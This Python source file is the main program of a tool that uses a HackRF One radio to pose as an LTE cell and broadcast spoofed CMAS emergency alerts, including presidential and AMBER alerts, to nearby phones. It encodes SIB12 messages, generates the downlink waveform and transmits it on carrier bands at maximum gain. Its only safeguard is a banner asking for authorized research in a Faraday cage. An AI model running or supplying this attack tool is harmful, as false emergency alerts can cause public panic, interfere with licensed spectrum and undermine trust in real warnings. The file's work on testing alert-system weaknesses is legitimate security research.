#!/usr/bin/env python3
"""
CMAS-HackRF Transmitter
Main application for broadcasting CMAS emergency alerts via HackRF.

This tool generates valid LTE downlink signals containing SIB12 messages
and transmits them using the HackRF One SDR.

Usage:
    sudo python3 cmas_hackrf_tx.py -i                    # Interactive mode
    sudo python3 cmas_hackrf_tx.py -t presidential       # Quick presidential alert
    sudo python3 cmas_hackrf_tx.py --dry-run -o alert.iq # Generate without TX
"""

import argparse
import sys
import time
import signal
import struct
import numpy as np
from typing import Optional

# Import our modules
from sib12_encoder import SIB12Encoder, CMASAlertType, decode_sib12_hex
from lte_phy import LTEPHYConfig, LTEWaveformGenerator


# Try to import HackRF
try:
    from python_hackrf import pyhackrf
    HAS_HACKRF = True
except ImportError:
    HAS_HACKRF = False
    print("Warning: python_hackrf not available. Install for TX support.")


# ANSI colors
class Colors:
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    BLUE = '\033[0;34m'
    CYAN = '\033[0;36m'
    NC = '\033[0m'


def print_banner():
    """Print tool banner."""
    banner = f"""
{Colors.CYAN}╔═══════════════════════════════════════════════════════════════════╗
║  {Colors.YELLOW}CMAS-HackRF{Colors.CYAN} - Emergency Alert Broadcast Tool                    ║
║  Based on 3GPP TS 36.331 / 23.041 / 23.038 / 36.211              ║
╠═══════════════════════════════════════════════════════════════════╣
║  {Colors.RED}⚠️  FOR AUTHORIZED SECURITY RESEARCH ONLY{Colors.CYAN}                       ║
║  {Colors.RED}⚠️  OPERATE ONLY IN A FARADAY CAGE{Colors.CYAN}                              ║
╚═══════════════════════════════════════════════════════════════════╝{Colors.NC}
"""
    print(banner)


def get_band_info(band: int) -> tuple:
    """Get default EARFCN and frequency for LTE band."""
    bands = {
        2: (600, 1930e6, "1900 MHz PCS"),
        4: (1950, 2110e6, "AWS-1 1700/2100 MHz"),
        12: (5010, 729e6, "700 MHz a/b/c"),
    }
    return bands.get(band, (5010, 729e6, "700 MHz"))


def float_to_int8(samples: np.ndarray) -> np.ndarray:
    """Convert complex float to int8 interleaved for HackRF."""
    clipped = np.clip(samples, -1.0, 1.0)
    scaled_real = (np.real(clipped) * 127).astype(np.int8)
    scaled_imag = (np.imag(clipped) * 127).astype(np.int8)
    
    interleaved = np.empty(len(samples) * 2, dtype=np.int8)
    interleaved[0::2] = scaled_real
    interleaved[1::2] = scaled_imag
    
    return interleaved


class CMASHackRFTransmitter:
    """Main transmitter class."""
    
    def __init__(self):
        self.device = None
        self.tx_config = None
        self._stop = False
        
    def initialize(self, freq_hz: float, sample_rate: float = 7.68e6, 
                   gain: int = 47) -> bool:
        """Initialize HackRF for transmission."""
        if not HAS_HACKRF:
            print(f"{Colors.RED}Error: python_hackrf not installed{Colors.NC}")
            return False
        
        try:
            pyhackrf.pyhackrf_init()
            self.device = pyhackrf.pyhackrf_open()
            
            if self.device is None:
                print(f"{Colors.RED}Error: Could not open HackRF{Colors.NC}")
                return False
            
            # Configure
            self.device.pyhackrf_set_sample_rate(sample_rate)
            
            # Baseband filter
            bb_bw = pyhackrf.pyhackrf_compute_baseband_filter_bw_round_down_lt(
                int(5e6)  # 5 MHz bandwidth
            )
            self.device.pyhackrf_set_baseband_filter_bandwidth(bb_bw)
            
            # Frequency and gain
            self.device.pyhackrf_set_freq(int(freq_hz))
            self.device.pyhackrf_set_txvga_gain(gain)
            self.device.pyhackrf_set_amp_enable(True)
            self.device.pyhackrf_set_antenna_enable(False)
            
            self.tx_config = {
                'freq': freq_hz,
                'sample_rate': sample_rate,
                'gain': gain
            }
            
            print(f"{Colors.GREEN}HackRF initialized:{Colors.NC}")
            print(f"  Frequency: {freq_hz/1e6:.3f} MHz")
            print(f"  Sample Rate: {sample_rate/1e6:.2f} MHz")
            print(f"  TX Gain: {gain} dB")
            
            return True
            
        except Exception as e:
            print(f"{Colors.RED}Error: {e}{Colors.NC}")
            return False
    
    def _tx_callback(self, device, buffer, buffer_length, valid_length):
        """Callback for TX streaming."""
        if self._stop:
            return -1
        
        # Fill with samples from our buffer
        if hasattr(self, '_sample_buffer') and self._sample_buffer is not None:
            buf = self._sample_buffer
            
            # Cyclic transmission
            if not hasattr(self, '_buffer_pos'):
                self._buffer_pos = 0
            
            # Copy samples
            samples_to_copy = valid_length
            for i in range(0, valid_length, 2):
                if self._buffer_pos >= len(buf):
                    self._buffer_pos = 0  # Wrap around
                
                buffer[i] = buf[self._buffer_pos]
                if i + 1 < valid_length:
                    buffer[i + 1] = buf[self._buffer_pos + 1] if self._buffer_pos + 1 < len(buf) else 0
                
                self._buffer_pos += 2
        else:
            # Fill with zeros
            buffer[:] = b'\x00' * valid_length
        
        return 0
    
    def transmit(self, samples_int8: np.ndarray) -> bool:
        """Start transmission."""
        if not self.device:
            return False
        
        self._sample_buffer = samples_int8
        self._buffer_pos = 0
        self._stop = False
        
        try:
            self.device.set_tx_callback(self._tx_callback)
            result = self.device.pyhackrf_start_tx()
            
            if result == 0:
                print(f"{Colors.GREEN}Transmission started{Colors.NC}")
                return True
            else:
                print(f"{Colors.RED}Failed to start TX: {result}{Colors.NC}")
                return False
                
        except Exception as e:
            print(f"{Colors.RED}TX error: {e}{Colors.NC}")
            return False
    
    def stop(self):
        """Stop transmission."""
        self._stop = True
        if self.device:
            try:
                self.device.pyhackrf_stop_tx()
            except:
                pass
    
    def close(self):
        """Close device."""
        self.stop()
        if self.device:
            try:
                self.device.pyhackrf_close()
            except:
                pass
        try:
            pyhackrf.pyhackrf_exit()
        except:
            pass


def generate_lte_signal(args) -> tuple:
    """Generate LTE waveform with CMAS message."""
    
    # Get band info
    earfcn_default, freq_hz, band_name = get_band_info(args.band)
    earfcn = args.earfcn if args.earfcn else earfcn_default
    
    # Calculate actual frequency from EARFCN
    if args.band == 2:
        freq_hz = 1930e6 + 0.1e6 * (earfcn - 600)
    elif args.band == 4:
        freq_hz = 2110e6 + 0.1e6 * (earfcn - 1950)
    else:  # Band 12
        freq_hz = 729e6 + 0.1e6 * (earfcn - 5010)
    
    print(f"\n{Colors.BLUE}Configuration:{Colors.NC}")
    print(f"  Band: {args.band} ({band_name})")
    print(f"  EARFCN: {earfcn}")
    print(f"  Frequency: {freq_hz/1e6:.3f} MHz")
    print(f"  PCI: {args.pci}")
    print(f"  PLMN: {args.mcc:03d}-{args.mnc:02d}")
    print(f"  Bandwidth: {args.n_rb} RBs ({args.n_rb*0.2:.1f} MHz)")
    print(f"  Alert Type: 0x{args.alert_type:04X}")
    print(f"  Message: \"{args.message}\"")
    
    # Encode SIB12
    print(f"\n{Colors.YELLOW}Encoding SIB12...{Colors.NC}")
    encoder = SIB12Encoder(
        message_id=args.alert_type,
        serial_number=0x3001
    )
    sib12_data = encoder.encode_sib12_per(args.message, segment_num=0, is_last=True)
    print(f"  SIB12 length: {len(sib12_data)} bytes")
    print(f"  SIB12 hex: {sib12_data.hex()}")
    
    # Verify by decoding
    decoded = decode_sib12_hex(sib12_data.hex())
    print(f"  Decoded message ID: 0x{decoded['message_id']:04X} ({decoded['alert_type']})")
    
    # Generate LTE waveform
    print(f"\n{Colors.YELLOW}Generating LTE waveform...{Colors.NC}")
    
    phy_config = LTEPHYConfig(
        pci=args.pci,
        n_rb_dl=args.n_rb,
        dl_earfcn=earfcn
    )
    
    generator = LTEWaveformGenerator(phy_config)
    
    # Generate frames
    num_frames = int(np.ceil(args.duration / 0.01))  # 10ms per frame
    print(f"  Generating {num_frames} frames ({args.duration}s)...")
    
    waveform = generator.generate_continuous(
        duration_sec=args.duration,
        sib12_data=sib12_data,
        start_sfn=0
    )
    
    print(f"  Generated {len(waveform)} samples")
    print(f"  Signal power: {10*np.log10(np.mean(np.abs(waveform)**2)):.2f} dB")
    print(f"  Peak amplitude: {np.max(np.abs(waveform)):.4f}")
    
    # Normalize to prevent clipping
    peak = np.max(np.abs(waveform))
    if peak > 0.9:
        waveform = waveform * (0.9 / peak)
        print(f"  Normalized to prevent clipping")
    
    # Convert to int8
    samples_int8 = float_to_int8(waveform)
    
    return samples_int8, freq_hz, waveform


def save_samples(samples_int8: np.ndarray, filename: str, complex_samples: np.ndarray = None):
    """Save samples to file."""
    # Save int8 format for HackRF
    with open(filename, 'wb') as f:
        f.write(samples_int8.tobytes())
    print(f"  Saved to {filename} ({len(samples_int8)} bytes)")
    
    # Also save complex float if provided
    if complex_samples is not None and filename.endswith('.iq'):
        cf_filename = filename.replace('.iq', '_complex32.iq')
        with open(cf_filename, 'wb') as f:
            f.write(complex_samples.astype(np.complex64).tobytes())
        print(f"  Complex32 saved to {cf_filename}")


def interactive_mode():
    """Run interactive menu."""
    print_banner()
    
    print("\nSelect alert type:")
    print("  1) Presidential Alert (cannot be disabled)")
    print("  2) Extreme Threat")
    print("  3) Severe Threat")
    print("  4) AMBER Alert")
    print("  5) Required Monthly Test")
    print("  6) Exercise Alert")
    
    choice = input("\nChoice [1-6]: ").strip() or "1"
    
    alert_types = {
        '1': CMASAlertType.PRESIDENTIAL_ALERT,
        '2': CMASAlertType.EXTREME_THREAT,
        '3': CMASAlertType.SEVERE_THREAT,
        '4': CMASAlertType.AMBER_ALERT,
        '5': CMASAlertType.RMT_TEST,
        '6': CMASAlertType.EXERCISE_ALERT,
    }
    alert_type = alert_types.get(choice, CMASAlertType.PRESIDENTIAL_ALERT)
    
    defaults = {
        '1': "PRESIDENTIAL ALERT: This is a test.",
        '2': "EXTREME ALERT: Severe weather warning.",
        '3': "SEVERE ALERT: Flash flood warning.",
        '4': "AMBER ALERT: Missing child in your area.",
        '5': "TEST ALERT: This is a test of the emergency system.",
        '6': "EXERCISE ALERT: This is a drill.",
    }
    
    default_msg = defaults.get(choice, defaults['1'])
    print(f"\nDefault message: {default_msg}")
    custom = input("Custom message (or Enter for default): ").strip()
    message = custom if custom else default_msg
    
    print("\nSelect LTE band:")
    print("  1) Band 2 - 1900 MHz (AT&T/Verizon)")
    print("  2) Band 4 - AWS (T-Mobile)")
    print("  3) Band 12 - 700 MHz (Extended range)")
    
    band_choice = input("\nChoice [1-3]: ").strip() or "3"
    bands = {'1': 2, '2': 4, '3': 12}
    band = bands.get(band_choice, 12)
    
    # Other params
    earfcn_default, _, _ = get_band_info(band)
    earfcn_in = input(f"EARFCN [{earfcn_default}]: ").strip()
    earfcn = int(earfcn_in) if earfcn_in else earfcn_default
    
    pci = input("PCI [1]: ").strip()
    pci = int(pci) if pci else 1
    
    gain = input("TX Gain (0-47) [47]: ").strip()
    gain = int(gain) if gain else 47
    
    duration = input("Duration seconds [60]: ").strip()
    duration = int(duration) if duration else 60
    
    # Build args
    class Args:
        pass
    
    args = Args()
    args.alert_type = alert_type
    args.message = message
    args.band = band
    args.earfcn = earfcn
    args.pci = pci
    args.mcc = 999
    args.mnc = 99
    args.n_rb = 25
    args.gain = gain
    args.duration = duration
    args.output = None
    args.dry_run = False
    
    return args


def main():
    """Main entry point."""
    parser = argparse.ArgumentParser(
        description='CMAS-HackRF: Emergency Alert Broadcast Tool'
    )
    
    parser.add_argument('-t', '--type',
                       choices=['presidential', 'extreme', 'severe', 'amber', 'test', 'exercise'],
                       default='presidential',
                       help='Alert type')
    
    parser.add_argument('-m', '--message',
                       default='PRESIDENTIAL ALERT: This is a test.',
                       help='Alert message')
    
    parser.add_argument('-b', '--band', type=int,
                       choices=[2, 4, 12],
                       default=12,
                       help='LTE band')
    
    parser.add_argument('-e', '--earfcn', type=int,
                       default=None,
                       help='EARFCN (auto-selected if not specified)')
    
    parser.add_argument('--pci', type=int, default=1,
                       help='Physical Cell ID (0-503)')
    
    parser.add_argument('--mcc', type=int, default=404,
                       help='Mobile Country Code')
    
    parser.add_argument('--mnc', type=int, default=20,
                       help='Mobile Network Code')
    
    parser.add_argument('--n-rb', type=int,
                       choices=[6, 15, 25, 50],
                       default=25,
                       help='Number of resource blocks')
    
    parser.add_argument('-g', '--gain', type=int, default=47,
                       help='TX gain 0-47 dB')
    
    parser.add_argument('-d', '--duration', type=int, default=60,
                       help='Transmission duration in seconds')
    
    parser.add_argument('-o', '--output',
                       help='Save samples to file')
    
    parser.add_argument('--dry-run', action='store_true',
                       help='Generate signal without transmitting')
    
    parser.add_argument('-i', '--interactive', action='store_true',
                       help='Interactive mode')
    
    parser.add_argument('--no-banner', action='store_true',
                       help='Skip banner')
    
    args = parser.parse_args()
    
    # Map alert type string to enum
    type_map = {
        'presidential': CMASAlertType.PRESIDENTIAL_ALERT,
        'extreme': CMASAlertType.EXTREME_THREAT,
        'severe': CMASAlertType.SEVERE_THREAT,
        'amber': CMASAlertType.AMBER_ALERT,
        'test': CMASAlertType.RMT_TEST,
        'exercise': CMASAlertType.EXERCISE_ALERT,
    }
    args.alert_type = type_map[args.type]
    
    # Print banner
    if not args.no_banner:
        print_banner()
    
    # Interactive mode
    if args.interactive:
        args = interactive_mode()
    
    # Generate signal
    samples_int8, freq_hz, complex_samples = generate_lte_signal(args)
    
    # Save if requested
    if args.output:
        print(f"\n{Colors.BLUE}Saving samples...{Colors.NC}")
        save_samples(samples_int8, args.output, complex_samples)
    
    # Transmit
    if not args.dry_run:
        print(f"\n{Colors.GREEN}Initializing HackRF...{Colors.NC}")
        
        tx = CMASHackRFTransmitter()
        
        if not tx.initialize(freq_hz, sample_rate=7.68e6, gain=args.gain):
            print(f"{Colors.RED}Failed to initialize HackRF{Colors.NC}")
            sys.exit(1)
        
        # Handle Ctrl+C
        def signal_handler(sig, frame):
            print(f"\n{Colors.YELLOW}Stopping...{Colors.NC}")
            tx.stop()
            tx.close()
            sys.exit(0)
        
        signal.signal(signal.SIGINT, signal_handler)
        
        # Start TX
        if tx.transmit(samples_int8):
            print(f"\n{Colors.CYAN}Transmitting... Press Ctrl+C to stop{Colors.NC}")
            
            try:
                while True:
                    time.sleep(1)
            except KeyboardInterrupt:
                pass
            finally:
                tx.close()
        else:
            tx.close()
            sys.exit(1)
    else:
        print(f"\n{Colors.YELLOW}Dry run - not transmitting{Colors.NC}")


if __name__ == "__main__":
    main()
